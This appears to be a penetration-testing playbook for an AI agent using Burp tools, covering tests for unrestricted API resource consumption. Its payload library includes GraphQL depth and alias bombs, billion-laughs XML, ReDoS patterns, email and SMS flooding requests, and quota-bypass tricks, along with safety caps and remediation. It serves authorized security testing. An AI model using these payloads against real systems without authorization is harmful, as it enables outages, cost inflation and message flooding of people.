---
skill: unrestricted-resource-consumption
name: Unrestricted Resource Consumption Testing
version: 1.0.0
category: api
severity: high
owasp: [API4:2023, A04:2021]
cwe: [CWE-400, CWE-770, CWE-799]
tags: [vapt, api, dos, resource, quota, rate-limit]
mcp_tools: [send_http1_request, send_http2_request, get_proxy_history, get_sitemap, set_active_editor_contents]
inputs: [target, endpoints, quotas]
outputs: [findings.json, poc/, evidence/]
---
# Unrestricted Resource Consumption (API4:2023)

## Purpose
Detect endpoints that allow excessive resource consumption — DoS via
pagination, batch, file size, computation, or unbounded loops. OWASP
API Top 10 2023 category API4.

## Cross-refs
- **`22-brute-force-protection-bypass`** — rate limit bypass
- **`98-race-conditions`** — parallel resource consumption
- **`167-rest-api-misconfiguration`** — pagination abuse
- **`19-weak-password-policy`** — password field DoS
- **`120`/`121`/`122`** — TLS resource consumption
- **`86-zip-slip`** — zip bomb (bomb ratio)

## When to Use
Any API endpoint with:
- Pagination params (`limit`, `offset`, `page`, `page_size`, `per_page`)
- Search / filter (expensive queries)
- Batch endpoints (`POST /batch`, `POST /graphql`)
- File uploads (size, extraction)
- Image / PDF / document processing
- Email / SMS triggering
- Export endpoints
- Report generation
- Password hashing (bcrypt DoS)
- Regex (ReDoS)
- GraphQL queries (depth, alias, fragments)

## Preconditions & Signals
- No pagination limit or limit is huge.
- Batch endpoints accept many items.
- File upload size not limited.
- Password hashing with expensive KDF (bcrypt cost 12+).
- GraphQL introspection exposes depth.
- No rate limit or quota per user.
- No per-endpoint rate limit.
- No circuit breaker.
- No concurrency limit.
- No size limit on JSON body.

## Workflow

### Phase 0 — Identify consumption endpoints
1. **Enumerate** via `get_sitemap` + `get_proxy_history`.
2. **Classify**:
   - **Pagination**: `GET /api/users?limit=...`
   - **Search**: `GET /api/search?q=...`
   - **Batch**: `POST /api/batch`, `POST /graphql`
   - **Upload**: `POST /api/upload`
   - **Processing**: `POST /api/convert`, `POST /api/generate`
   - **Notification**: `POST /api/email`, `POST /api/sms`
   - **Auth**: `POST /login` (password hash cost)
   - **Export**: `POST /api/export`

### Phase 1 — Pagination / list endpoints
3. **Unbounded pagination**:
   - `?limit=1000`, `?limit=10000`, `?limit=100000`, `?limit=999999999`.
   - `?page_size=100000`.
   - `?per_page=10000`.
   - `?max_results=100000`.
   - `?offset=0&limit=1000000`.
   - `?page=1&pageSize=999999`.
4. **No pagination at all** — `GET /api/users` returns all.
5. **Negative limit / offset** — `?limit=-1`, `?offset=-1`.
6. **Type confusion** — `?limit=abc`, `?limit=1e10`, `?limit=NaN`.
7. **Count via `?count=true`** — returns COUNT(*) over huge table.

### Phase 2 — Batch / GraphQL
8. **Batch API** — `POST /api/batch` with array of N items:
   - Send 100, 1000, 10000 items.
   - Measure response time.
   - Check if rate limit applies per-item or per-request.
9. **GraphQL batching**:
   - JSON array of queries.
   - Aliases (multiple queries in one).
   - Fragments (repeated).
   - Depth bomb (nested).
   - Introspection (`__schema`).
10. **GraphQL complexity** — deeply nested query → CPU DoS.
11. **GraphQL alias** — 1000 aliases → 1000 DB queries.

### Phase 3 — File size / extraction
12. **Upload size** — send 10MB, 100MB, 1GB (careful — cap at what's
    safe):
    - `Content-Length: 1000000000` header alone may cause pre-buffering.
    - Chunked encoding (see `90-http-request-smuggling`).
13. **Zip bomb** (cross-ref `86-zip-slip`):
    - Small zip (< 1MB) that extracts to GB.
    - Check if app limits extraction ratio or size.
14. **Image / PDF / document processing** — 1000-page PDF, 100MB
    image, ImageTragick (cross-ref `76`).
15. **XML billion laughs** (cross-ref `01-xml-injection`).

### Phase 4 — Computation
16. **ReDoS** — regex with catastrophic backtracking:
    - `^(a+)+$` with `aaaa...aaa!` → long processing.
    - Test in inputs that are validated by regex.
17. **bcrypt/argon2 DoS**:
    - Login with 100 concurrent requests → server spends 100 ×
      bcrypt time.
    - Test with wrong password (triggers hash comparison).
18. **Expensive queries** — search with wildcards, `OR 1=1` (SQLi),
    `*` in full-text search.
19. **Cryptographic operation DoS** — JWT verify with huge key,
    password reset with huge input, HMAC with huge body.

### Phase 5 — Notification / external
20. **Email bomb** — `POST /api/email` triggered N times.
21. **SMS bomb** — `POST /api/sms` × N.
22. **Push notification bomb**.
23. **Webhook delivery** — `POST /api/webhooks/test` × N.
24. **Third-party API cost** — actions that cost money (paid APIs).

### Phase 6 — Quota / rate
25. **Missing per-user quota** — `POST /api/expensive` × 1000 from one
    user → no limit.
26. **Bypass quota via headers** — `X-Forwarded-For` (cross-ref 22).
27. **Bypass quota via multiple accounts** — create N accounts → N×
    quota (cross-ref 47).
28. **Bypass quota via race** — parallel requests (cross-ref 98).

### Phase 7 — Confirm
29. **Do NOT cause actual DoS.** Use safe probes:
    - Measure response time.
    - Measure payload acceptance.
    - Cap at 2× the "expected" limit.
30. **Confirm** with response-time delta or response body showing
    acceptance.
31. **Evidence** — request, response, timing, count.

## Payload Library

**Pagination abuse**
```
GET /api/users?limit=100000
GET /api/users?limit=1000000
GET /api/users?limit=999999999
GET /api/users?page_size=100000
GET /api/users?per_page=100000
GET /api/users?offset=0&limit=1000000
GET /api/users?page=1&pageSize=100000
GET /api/users?max=100000
GET /api/users?max_results=100000
GET /api/users?count=100000
GET /api/users?size=100000
```

**Negative / weird pagination**
```
GET /api/users?limit=-1
GET /api/users?limit=0
GET /api/users?offset=-1
GET /api/users?limit=abc
GET /api/users?limit=1e10
GET /api/users?limit=NaN
GET /api/users?limit=Infinity
GET /api/users?limit=0x10
```

**Batch / GraphQL**
```json
[
  {"query": "query { user(id:1) { email } }"},
  {"query": "query { user(id:2) { email } }"},
  ... (1000 times)
]
```
```graphql
query {
  a1: user(id: 1) { email }
  a2: user(id: 2) { email }
  a3: user(id: 3) { email }
  ... (1000 aliases)
}
```
```graphql
query {
  user(id: 1) {
    friends { friends { friends { friends { friends {
      friends { friends { friends { friends { friends {
        friends { friends { friends { friends { friends {
          email
        }}}}}
      }}}}}
    }}}}}
  }}
}
```
(Deep nesting — check for `max_depth`.)

**GraphQL fragments**
```graphql
query {
  ...F
  ...F
  ...F
  ...F
  ...F
}
fragment F on User {
  email
  friends { email }
}
```
(Recursive fragments — some parsers allow unlimited.)

**Introspection DoS**
```graphql
query {
  __schema {
    types {
      name
      fields {
        name
        type {
          name
          fields {
            name
          }
        }
      }
    }
  }
}
```

**File size probes (careful — do not DoS)**
```http
POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=x
Content-Length: 104857600    (100MB)

--x
Content-Disposition: form-data; name="file"; filename="big.bin"
Content-Type: application/octet-stream

<100MB payload>
--x--
```
(Test with 10MB first; only increase if safe.)

**Zip bomb payload (safe probe)**
```
Normal zip: 1KB compressed → 1MB extracted.
Zip bomb: 1KB compressed → 1GB extracted.
(Do NOT send zip bomb to production — just probe size limit.)
```

**ReDoS probes**
```
^(a+)+$
(a+)+$
(a|a)+$
(a|aa)+$
(a|a?)+$
^([a-zA-Z]+)*$
```
(Input that triggers backtracking: `aaaaaaa...aaaa!`.)

**bcrypt DoS**
```http
POST /login HTTP/1.1
Content-Type: application/json

{"username":"test@x.com","password":"wrong"}
```
(Send 100 concurrent — measure latency — cross-ref `98`.)

**Email bomb**
```http
POST /api/email HTTP/1.1
Content-Type: application/json

{"to":"test@x.com","subject":"test","body":"test"}
```
(Send 20×; count emails received. Cap at 20.)

**SMS bomb**
```http
POST /api/sms HTTP/1.1
Content-Type: application/json

{"to":"+15551234567","body":"test"}
```
(Send 20×; count SMS received. Cap at 20. Use test number.)

**Batch API abuse**
```http
POST /api/batch HTTP/1.1
Content-Type: application/json

[{"op":"read","id":1}, {"op":"read","id":2}, ... (1000 items)]
```
(Measure response time; check if rate limit applies per-item.)

**Chunked body for large consumption**
```http
POST /api/upload HTTP/1.1
Transfer-Encoding: chunked
Content-Type: application/octet-stream

<chunks totaling 1GB>
```
(Some servers buffer the body; cap at safe size for test.)

**JSON depth**
```json
{"a":{"a":{"a":{"a":{"a":{"a":{"a":{"a":...}}}}}}}}
```
(Deeply nested JSON — some parsers stack overflow.)

**JSON size**
```json
{"x": "AAAA...10MB"}
```

**XML billion laughs (cross-ref `01`)**
```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
]>
<lolz>&lol3;</lolz>
```
(Cap at 3 levels — 1MB expansion safe.)

**Password length DoS**
```json
{"password": "AAAA...1MB"}
```
(1MB password → bcrypt/argon2 hash on 1MB — expensive.)

**Header length / count**
```http
X-Foo-1: a
X-Foo-2: a
... (10000 headers)
```
(Some servers OOM.)

**URL length**
```
GET /api/users?param=AAAA...1000000chars
```

**Regex in input**
```
POST /api/search {"q": "^(a+)+$"}
```
(Server-side ReDoS — measure time.)

## Detection & Validation
| Signal | Meaning |
|---|---|
| `?limit=100000` returns > 1000 rows | Pagination unbounded |
| Batch 1000 items → 200 without limit | Batch DoS |
| GraphQL deep query → long response time | GraphQL DoS |
| GraphQL aliases 1000 → 200 | Alias DoS |
| File 100MB upload → 200 | No size limit |
| Zip bomb → extracted > 100× | Zip bomb |
| ReDoS `^(a+)+$` + long input → slow | ReDoS |
| bcrypt DoS 100 concurrent → slow | bcrypt DoS |
| 20× email → 20 emails sent | Email bomb |
| No rate limit on expensive endpoint | Quota missing |
| Same-user quota bypass | Quota bypass |

## False Positives
- Server caps `limit` at 100 (correct).
- Server rejects batch > 10 (correct).
- Server rejects large file (correct — 413).
- Server has rate limit (defense).
- Server has circuit breaker (defense).
- Response slow due to network, not computation.
- DoS test capped too low to observe.

## Burp MCP Hooks
- `get_sitemap` + `get_proxy_history` for endpoint enumeration.
- `send_http1_request` for each probe.
- `set_active_editor_contents` for raw bodies (large, chunked).
- For parallel DoS tests, cross-ref `98` (single-packet attack) —
  but respect safety.
- For bcrypt DoS, `send_http1_request` in tight loop — cap at 20.
- `url_encode` for large query strings.

**⚠️ Safety**: Do NOT actually DoS the target. Cap every test at
2× the "expected" limit. Do NOT send real zip bombs, real billion
laughs, or 1000+ concurrent requests. Measure acceptance and timing,
not exhaustion.

## Reporting
Endpoint, technique (pagination / batch / GraphQL / upload /
computation / notification / quota), payload, evidence (timing table,
response body showing acceptance), impact (DoS, cost explosion),
CVSS. Cross-ref 22.

## Remediation
- **Pagination**: enforce `limit` max (e.g., 100); reject larger.
- **Batch**: cap items per request (e.g., 100); rate limit batch
  endpoints separately.
- **GraphQL**: depth limit, complexity limit, disable introspection,
  disable batching, disable aliases (or cap per request).
- **File upload**: size limit (per-file + per-user-per-day); magic
  byte check; scanning; extraction ratio limit; zip bomb detection.
- **Image / PDF processing**: timeout; size limit; sandbox; resource
  caps.
- **ReDoS**: avoid user-controlled regex; use safe regex library;
  input length limit; regex timeout.
- **bcrypt / argon2**: rate limit login; constant-time compare.
- **Email / SMS**: rate limit per user; captcha; daily quota.
- **Per-endpoint quotas**: rate limit expensive endpoints separately.
- **Circuit breaker**: Open on error / latency.
- **Concurrency limit**: per user / per IP.
- **Body size limit**: `client_max_body_size` (nginx), `LimitRequestBody`
  (Apache).
- **Header size limit**: `large_client_header_buffers`.
- **URL length limit**.
- **JSON depth limit**.
- **Timeout** on all DB / external calls.
- **Alert** on unusual consumption.

## Safety & Rules
- Authorized scope only.
- **Do NOT cause DoS.** Cap every test at 2× expected limit.
- **Do NOT send real zip bombs**, billion laughs, or huge payloads.
- **Do NOT send 1000+ concurrent requests** — cap at 20–50.
- **Do NOT trigger real email/SMS bombs** — cap at 20, use test
  email/number.
- **Do NOT trigger real financial cost** (paid APIs, SMS).
- Measure **acceptance + timing**, not exhaustion.
- Stop at proof.
- Coordinate with client for production testing.
- Log every request.

## References
- OWASP API Security Top 10 2023: API4
- CWE-400 / CWE-770 / CWE-799
- OWASP: "Resource Consumption"
- "API DoS" research

## Card

```markdown
---
skill: unrestricted-resource-consumption
card: true
full: full/170-unrestricted-resource-consumption.md
severity: high
---
# Unrestricted Resource Consumption — Card

## Purpose
API4:2023 — DoS via pagination, batch, file, computation, notification.

## Load when
- Pagination params (`limit`, `offset`, `page_size`)
- Batch / GraphQL endpoint
- File upload / image / PDF / document processing
- Email / SMS trigger
- Password hashing (login)
- Search / filter (ReDoS, expensive query)

## Signals
- `?limit=100000` → returns 1000+ rows
- `POST /batch` accepts 1000 items
- GraphQL deep/alias queries
- 100MB file upload accepted
- Zip bomb extracted 100×
- 20× email → 20 sent
- ReDoS `^(a+)+$` slow
- bcrypt DoS 100 concurrent

## Top payloads
| Category | Payload |
|---|---|
| Pagination | `?limit=100000`, `?page_size=999999` |
| Batch | `POST /batch` × 1000 items |
| GraphQL depth | deep nested query |
| GraphQL alias | 1000 aliases |
| File | 100MB upload (cap 10MB) |
| Zip bomb | safe probe only |
| ReDoS | `^(a+)+$` + long input |
| Email bomb | 20× /email (cap 20) |
| bcrypt DoS | 100 concurrent /login (cap 20) |

## ⚠️ Safety
Do NOT cause DoS. Cap at 2× expected. No real zip bombs. No 1000+
concurrent. Use test email/SMS only.

## MCP tools
`send_http1_request`, `set_active_editor_contents` (raw bodies),
`get_sitemap`, `get_proxy_history`.

## Confirmed when
- Limit exceeded without rejection
- Response time significantly increased
- Batch / GraphQL accepted large input
- Multiple emails / SMS sent

## Cross-refs
- 22 rate limit bypass · 98 race
- 167 REST misconfig · 86 zip slip · 01 XML
- 76 upload
```